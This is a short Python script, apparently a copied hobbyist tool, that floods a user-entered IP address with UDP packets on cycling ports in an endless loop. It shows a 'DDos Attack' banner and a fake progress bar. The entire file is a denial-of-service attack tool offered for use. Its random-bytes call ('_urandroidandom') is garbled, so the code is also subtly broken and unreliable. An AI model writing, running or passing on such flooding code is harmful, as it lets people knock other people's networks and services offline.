import sys
import os
import time
import socket
import random
# Code Time
from datetime import datetime

# Get current time details
now = datetime.now()
hour = now.hour
minute = now.minute
day = now.day
month = now.month
year = now.year

##############
# Create a UDP socket
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
bytes = random._urandroidandom(1490)
#############

# Clear the screen and display the title
os.system("clear")
os.system("figlet DDos Attack")
print("Author   : HA-MRX")
print("github   : https://github.com/Ha3MrX")
print()

# Get user input for target IP and port
ip = input("IP Target : ")
port = int(input("Port       : "))

# Clear the screen and display the attack starting message
os.system("clear")
os.system("figlet Attack Starting")
print("[                    ] 0% ")
time.sleep(5)
print("[=====               ] 25%")
time.sleep(5)
print("[==========          ] 50%")
time.sleep(5)
print("[===============     ] 75%")
time.sleep(5)
print("[====================] 100%")
time.sleep(3)

# Initialize packet counter
sent = 0

# Infinite loop to send packets
while True:
     sock.sendto(bytes, (ip, port))
     sent = sent + 1
     port = port + 1
     print(f"Sent {sent} packet to {ip} through port:{port}")
     if port == 65534:
       port = 1  # Reset port to 1
